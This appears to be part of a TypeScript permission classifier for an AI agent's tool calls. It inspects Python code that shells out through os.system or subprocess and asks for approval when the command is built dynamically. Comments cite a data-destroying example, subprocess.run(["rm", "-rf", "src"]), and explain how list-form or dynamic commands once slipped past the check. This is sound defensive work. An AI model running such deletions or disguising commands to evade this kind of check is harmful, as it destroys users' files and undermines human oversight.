  // old regex matched a quoted-literal first argument ONLY — subprocess.run(
  // ["rm", "-rf", "src"]) (list form) and subprocess.run(cmd) (variable /
  // f-string) shelled out with NO classification at all. Now: literal →
  // classified; argv list → every literal element classified (a single
  // non-literal element escalates); anything else dynamic → "ask".
  for (const m of code.matchAll(/(?:os\.system|os\.popen|subprocess\.\w+)\s*\(/g)) {
    const firstArg = pyFirstArg(code.slice((m.index ?? 0) + m[0].length));
    if (!firstArg) continue; // unparseable call site — the other tiers still apply
    if (firstArg.kind === "literal") {
      const inner = classifyBashCommand(firstArg.text, cwd);
      if (inner.verdict !== "allow") return inner;
    } else if (firstArg.kind === "list" && !firstArg.nonLiteral) {
      const inner = classifyBashCommand(firstArg.text, cwd);
      if (inner.verdict !== "allow") return inner;
    } else {
      return {
        verdict: "ask",
        reason: "the python payload shells out through a dynamically built command (variable, f-string, or a non-literal argv element) the classifier cannot inspect — approve only if you recognize it",
      };
    }
  }

  return { verdict: "allow", reason: "" };
}

type PyFirstArg =
  | { kind: "literal"; text: string }
  | { kind: "list"; text: string; nonLiteral: boolean }
  | { kind: "dynamic" };

/** Inspect the first argument of a Python call site (`rest` begins right
 *  after the opening paren). Regex-grade — not a parser — but errs toward
 *  "dynamic" (→ ask) whenever the argument is not a plain literal or an
 *  argv list of plain literals. Pure + unit-testable. */
function pyFirstArg(rest: string): PyFirstArg | null {
  let i = 0;
  while (i < rest.length && /\s/.test(rest[i])) i++;
  // raw/bytes prefixes before a quote stay literal; an f-prefix interpolates
  // (dynamic); anything else non-quote is a dynamic expression outright.
  const prefix = /^(?:[a-zA-Z]{1,2})(?=['"])/.exec(rest.slice(i));
  if (prefix) {
    if (/f/i.test(prefix[0])) return { kind: "dynamic" };
    i += prefix[0].length;
  }
  const c = rest[i];
  if (!c) return null;
  if (c === '"' || c === "'") {
    const quote = c;
    let text = "";
    i++;
    while (i < rest.length) {
      const ch = rest[i];
      if (ch === "\\" && i + 1 < rest.length) { text += ch + rest[i + 1]; i += 2; continue; }
      if (ch === quote) { i++; break; }
      text += ch; i++;
    }
    // anything but an argument separator right after the literal —
    // concatenation, .format(), % — makes the shell text dynamic.
    if (!/^\s*[,)]/.test(rest.slice(i))) return { kind: "dynamic" };
    return { kind: "literal", text };
  }
  if (c === "[") {
    let depth = 0, end = -1;
    for (let j = i; j < rest.length; j++) {
      const ch = rest[j];
      if (ch === "[") depth++;
      else if (ch === "]") { depth--; if (depth === 0) { end = j; break; } }
    }
    if (end === -1) return { kind: "dynamic" };
    const body = rest.slice(i + 1, end);
    let nonLiteral = false;
    const parts: string[] = [];
    let k = 0;
    while (k < body.length) {
      const ch = body[k];
      if (ch === '"' || ch === "'") {
        const q = ch; k++;
        let lit = "";
        while (k < body.length) {
          const c2 = body[k];
          if (c2 === "\\" && k + 1 < body.length) { lit += c2 + body[k + 1]; k += 2; continue; }
          if (c2 === q) { k++; break; }
          lit += c2; k++;
        }
        parts.push(lit);
        continue;
      }
      if (/[a-z]/i.test(ch) && (body[k + 1] === '"' || body[k + 1] === "'")) { k++; continue; } // r/b prefix
      if (/\s/.test(ch) || ch === ",") { k++; continue; }
      nonLiteral = true; // variable, nested call, comprehension, **kwarg …
      break;
    }
    // re-join as the shell line it will BECOME — elements glued together
    // ("rm-rfsrc") would defeat every verb pattern in classifyBashCommand
    return { kind: "list", text: parts.join(" "), nonLiteral };
  }
  return { kind: "dynamic" };
}
